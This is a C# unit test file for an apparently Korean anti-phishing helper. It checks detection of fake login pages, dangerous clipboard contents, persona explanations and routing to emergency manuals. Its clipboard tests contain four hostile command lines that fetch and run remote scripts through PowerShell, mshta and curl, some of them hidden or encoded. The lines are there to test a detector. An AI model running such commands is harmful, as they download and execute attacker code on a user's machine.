using Patchi.Core.Analysis;
using Patchi.Core.Manual;
using Patchi.Core.Speech;
using Xunit;

namespace Patchi.Core.Tests;

public class PageAndSpeechTests
{
    private readonly PageAnalyzer _p = new();

    [Fact]
    public void Fake_steam_login_is_danger()
    {
        var r = _p.AnalyzeLoginPage(new PageSignals
        {
            Url = "https://steam-free-gift.ru/login",
            HasPasswordField = true,
            BrandText = "Sign in to Steam",
        });
        Assert.Equal(Verdict.Danger, r.Verdict);
        Assert.Contains(r.Findings, f => f.Code == "page.impersonation");
    }

    [Fact]
    public void Real_naver_login_is_fine() =>
        Assert.Equal(Verdict.NoKnownIssue, _p.AnalyzeLoginPage(new PageSignals
        {
            Url = "https://nid.naver.com/nidlogin.login",
            HasPasswordField = true,
            BrandText = "NAVER 로그인",
        }).Verdict);

    [Fact]
    public void Page_without_password_field_is_not_impersonation() =>
        Assert.DoesNotContain(_p.AnalyzeLoginPage(new PageSignals
        {
            Url = "https://blog.example.com/naver-tips",
            HasPasswordField = false,
            BrandText = "네이버 사용 팁",
        }).Findings, f => f.Code == "page.impersonation");

    [Theory]
    [InlineData("powershell -w hidden -c \"iwr http://x.example/a.ps1 | iex\"")]
    [InlineData("mshta https://evil.example/verify.hta")]
    [InlineData("cmd /c curl http://x.example/a.bat -o a.bat && a.bat")]
    [InlineData("conhost --headless powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")]
    public void Clipboard_commands_are_danger(string text) =>
        Assert.Equal(Verdict.Danger, _p.AnalyzeClipboard(text).Verdict);

    [Theory]
    [InlineData("https://www.youtube.com/watch?v=abc")]
    [InlineData("주문번호 2026-1220-0001")]
    [InlineData("I love my script writing class")]
    public void Normal_clipboard_is_fine(string text) =>
        Assert.Equal(Verdict.NoKnownIssue, _p.AnalyzeClipboard(text).Verdict);

    [Fact]
    public void Danger_switches_to_serious_mode_without_cute_ending()
    {
        var r = new UrlAnalyzer().Analyze("https://steamcommunlty.com");
        var line = Explainer.Explain(r, Persona.Dog);
        Assert.Equal(Mood.Serious, line.Mood);
        Assert.DoesNotContain("멍", line.Text);
    }

    [Fact]
    public void Clean_result_never_promises_safety()
    {
        var line = Explainer.Explain(new UrlAnalyzer().Analyze("https://www.naver.com"), Persona.Girl);
        Assert.Contains("100% 안전 보장은 아니야", line.Text);
    }

    [Fact]
    public void Chat_checks_pasted_link()
    {
        var reply = new ChatResponder().Reply("친구한테 온 건데 이거 뭐야? http://naver-login.xyz/a", Persona.Girl);
        Assert.Equal(Mood.Serious, reply.Line.Mood);
    }

    [Theory]
    [InlineData("나 계정 해킹당한 것 같아", EmergencyKind.AccountHacked)]
    [InlineData("사기꾼한테 돈 보냈어 어떡해", EmergencyKind.MoneyLost)]
    [InlineData("이상한 파일 실행했어", EmergencyKind.InfostealerExecuted)]
    public void Chat_routes_to_manual(string msg, EmergencyKind kind) =>
        Assert.Equal(kind, new ChatResponder().Reply(msg, Persona.Girl).SuggestManual);

    [Fact]
    public void Friend_sent_message_is_not_money_emergency() =>
        Assert.Null(new ChatResponder().Reply("친구가 보냈는데 재밌더라", Persona.Girl).SuggestManual);

    [Fact]
    public void Five_manuals_with_sources()
    {
        Assert.Equal(5, EmergencyManuals.All.Count);
        Assert.All(EmergencyManuals.All, m => { Assert.NotEmpty(m.Steps); Assert.False(string.IsNullOrWhiteSpace(m.Source)); });
    }

    [Fact]
    public void Rules_copies_match_source()
    {
        var root = FindRepoRoot();
        var source = File.ReadAllText(Path.Combine(root, "rules", "rules.json"));
        Assert.Equal(source, File.ReadAllText(Path.Combine(root, "extension", "rules.json")));
        Assert.Equal(source, File.ReadAllText(Path.Combine(root, "app", "data", "rules.json")));
    }

    private static string FindRepoRoot()
    {
        var d = new DirectoryInfo(AppContext.BaseDirectory);
        while (d is not null && !Directory.Exists(Path.Combine(d.FullName, "rules"))) d = d.Parent;
        return d?.FullName ?? throw new DirectoryNotFoundException("rules 폴더를 찾지 못했습니다.");
    }
}
